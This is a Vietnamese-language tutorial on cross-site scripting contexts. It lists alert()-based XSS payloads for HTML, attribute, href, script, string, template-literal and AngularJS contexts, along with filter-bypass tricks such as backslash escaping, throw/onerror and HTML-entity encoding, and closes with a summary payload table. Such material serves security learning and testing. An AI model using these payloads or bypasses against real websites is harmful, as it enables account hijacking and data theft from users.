# XSS Contexts (Ngữ cảnh Cross-Site Scripting)

Khi kiểm tra **Reflected XSS** và **Stored XSS**, một nhiệm vụ then chốt là xác định **XSS context**:

- **Vị trí** trong response nơi dữ liệu do kẻ tấn công kiểm soát xuất hiện
- Bất kỳ **input validation** hoặc xử lý nào mà ứng dụng thực hiện trên dữ liệu đó

Dựa trên các thông tin này, có thể chọn một hoặc nhiều **XSS payload** ứng viên và kiểm tra tính hiệu quả của chúng.

---

## 1. XSS giữa các HTML Tag

Khi **XSS context** là văn bản nằm giữa các **HTML tag**, cần chèn các **HTML tag** mới được thiết kế để kích hoạt thực thi **JavaScript**.

Một số cách hữu ích để thực thi **JavaScript**:
```html
<script>alert(document.domain)</script>
<img src=1 onerror=alert(1)>
```

---

## 2. XSS trong Thuộc tính HTML Tag

### Thoát khỏi thuộc tính và tag

Khi **XSS context** nằm trong giá trị thuộc tính **HTML tag**, đôi khi có thể kết thúc giá trị thuộc tính, đóng tag và chèn tag mới:
```html
"><script>alert(document.domain)</script>
```

### Chèn event handler mới

Thông thường, **dấu ngoặc nhọn** bị chặn hoặc **encode**, nên đầu vào không thể thoát khỏi tag. Trong trường hợp đó, có thể chèn thuộc tính mới tạo ra ngữ cảnh có thể thực thi script, chẳng hạn như **event handler**:
```html
" autofocus onfocus=alert(document.domain) x="
```

**Payload** trên tạo ra sự kiện `onfocus` thực thi **JavaScript** khi phần tử nhận **focus**, đồng thời thêm thuộc tính `autofocus` để kích hoạt tự động mà không cần tương tác người dùng. Phần `x="` dùng để sửa lại phần markup phía sau.

### javascript: pseudo-protocol trong href

Khi **XSS context** nằm trong thuộc tính `href` của thẻ **anchor**, có thể dùng **javascript pseudo-protocol** để thực thi script mà không cần kết thúc giá trị thuộc tính:
```html
<a href="javascript:alert(document.domain)">
```

### Khai thác qua Access Keys trong Canonical Tag

Một số trang web **encode dấu ngoặc nhọn** nhưng vẫn cho phép chèn thuộc tính. Trong trường hợp đó, có thể khai thác bằng **access keys** — cho phép định nghĩa một phím tắt khi nhấn kết hợp với các phím khác sẽ kích hoạt sự kiện. Kỹ thuật này hoạt động ngay cả trên các **canonical tag** ẩn.

---

## 3. XSS trong JavaScript

Khi **XSS context** nằm trong **JavaScript** có sẵn trong response, có nhiều tình huống khác nhau đòi hỏi các kỹ thuật khác nhau.

### Kết thúc script hiện tại

Trong trường hợp đơn giản nhất, có thể đóng **script tag** bao quanh **JavaScript** hiện tại và chèn **HTML tag** mới:

Giả sử **XSS context** như sau:
```html
<script>
...
var input = 'controllable data here';
...
</script>
```

Có thể dùng **payload** sau để thoát khỏi **JavaScript** hiện tại:
```html
</script><img src=1 onerror=alert(document.domain)>
```

> **Lý do hoạt động:** Trình duyệt thực hiện **HTML parsing** trước để xác định các phần tử trang bao gồm các khối **script**, sau đó mới thực hiện **JavaScript parsing**. **Payload** trên khiến **script** gốc bị lỗi với **string literal** chưa kết thúc, nhưng điều đó không ngăn **script** tiếp theo được phân tích cú pháp và thực thi.

---

### Thoát khỏi JavaScript String

Khi **XSS context** nằm trong **string literal** có dấu ngoặc kép, thường có thể thoát khỏi **string** và thực thi **JavaScript** trực tiếp. Cần sửa lại **script** sau **XSS context** để tránh lỗi cú pháp.

Một số cách hữu ích để thoát khỏi **string literal**:
```javascript
'-alert(document.domain)-'
';alert(document.domain)//
```

#### Vượt qua escape dấu ngoặc đơn bằng backslash

Một số ứng dụng ngăn thoát khỏi **JavaScript string** bằng cách **escape** dấu ngoặc đơn với **backslash**. Tuy nhiên, nhiều ứng dụng mắc lỗi khi quên **escape** chính ký tự **backslash**. Khi đó có thể dùng **backslash** của mình để vô hiệu hóa **backslash** do ứng dụng thêm vào:

**Đầu vào:**
```
';alert(document.domain)//
```
được chuyển đổi thành
```
\';alert(document.domain)//
```
**Payload thay thế:**
```
\';alert(document.domain)//
```
cái được chuyển thành
```
\\';alert(document.domain)//
```
> **Backslash đầu tiên** khiến **backslash thứ hai** được hiểu là ký tự thường → Dấu ngoặc đơn trở thành **string terminator** → Tấn công thành công.

---

### Vượt qua bộ lọc ký tự bằng throw Statement

Khi **WAF** hoặc trang web hạn chế ký tự được phép, dùng lệnh `throw` với **exception handler** để gọi hàm **mà không cần dấu ngoặc đơn**:
```javascript
onerror=alert;throw 1
```

- `onerror=alert` — Gán `alert()` làm **global exception handler**
- `throw 1` — Truyền giá trị `1` đến **exception handler**
- Kết quả: `alert(1)` được gọi mà **không dùng dấu ngoặc**

---

### Sử dụng HTML-encoding để vượt qua Input Filter

Khi **XSS context** nằm trong **JavaScript** bên trong **thuộc tính tag** được trích dẫn (như **event handler**), trình duyệt sẽ **HTML-decode** giá trị thuộc tính **trước khi xử lý JavaScript**. Có thể lợi dụng điều này để vượt qua **input filter**.

**XSS context:**
```html
<a href="#" onclick="... var input='controllable data here'; ...">
```

**Payload** (dùng HTML entity `&apos;` thay cho dấu ngoặc đơn bị chặn):
```html
&apos;-alert(document.domain)-&apos;
```

> Trình duyệt decode `&apos;` thành dấu ngoặc đơn trước khi chạy **JavaScript** → Dấu ngoặc trở thành **string delimiter** → Tấn công thành công.

---

## 4. XSS trong JavaScript Template Literals

**Template literal** dùng **dấu backtick** và cú pháp `${...}` để nhúng biểu thức **JavaScript**. Khi **XSS context** nằm trong **template literal**, **không cần kết thúc literal** — chỉ cần dùng `${...}`:

**XSS context:**
```html
<script>
...
var input = `controllable data here`;
...
</script>
```

**Payload:**
```javascript
${alert(document.domain)}
```

---

## 5. XSS qua Client-Side Template Injection

Các trang web dùng **client-side template framework** như **AngularJS** để render động. Nếu nhúng đầu vào người dùng vào **template** theo cách không an toàn, kẻ tấn công có thể chèn **template expression** độc hại để khởi động tấn công **XSS** — ngay cả khi không có **dấu ngoặc nhọn** hay **event handler** truyền thống.

---

## Summary

| XSS Context | Kỹ thuật | Payload ví dụ |
|---|---|---|
| **Giữa HTML tag** | Chèn tag mới | `<img src=1 onerror=alert(1)>` |
| **Trong thuộc tính HTML** | Thoát thuộc tính hoặc chèn event handler | `" autofocus onfocus=alert(1) x="` |
| **Trong href** | javascript pseudo-protocol | `javascript:alert(document.domain)` |
| **Trong script tag** | Đóng script tag | `</script><img src=1 onerror=alert(1)>` |
| **Trong JS string** | Thoát string literal | `';alert(1)//` |
| **Backslash escaped** | Double backslash bypass | `\';alert(1)//` |
| **WAF / bộ lọc ký tự** | throw + exception handler | `onerror=alert;throw 1` |
| **Event handler attribute** | HTML-encoding | `&apos;-alert(1)-&apos;` |
| **Template literal** | `${}` expression injection | `${alert(document.domain)}` |
| **AngularJS template** | Template expression injection | `{{constructor.constructor('alert(1)')()}}` |

**Điểm mấu chốt cần nhớ:**
- **Xác định ngữ cảnh** trước — sai ngữ cảnh dẫn đến **payload** không hoạt động
- **`innerHTML`** không nhận `<script>` — dùng `<img onerror>` thay thế
- Trình duyệt **HTML-decode** thuộc tính trước khi chạy **JavaScript** — có thể bypass **input filter** bằng **HTML entities**
- **Template literal** không cần thoát string — chỉ cần `${...}`
- Khi **dấu ngoặc** bị chặn, dùng `throw` + **exception handler**
- Luôn **sửa lại cú pháp** sau **XSS context** để tránh lỗi ngăn script thực thi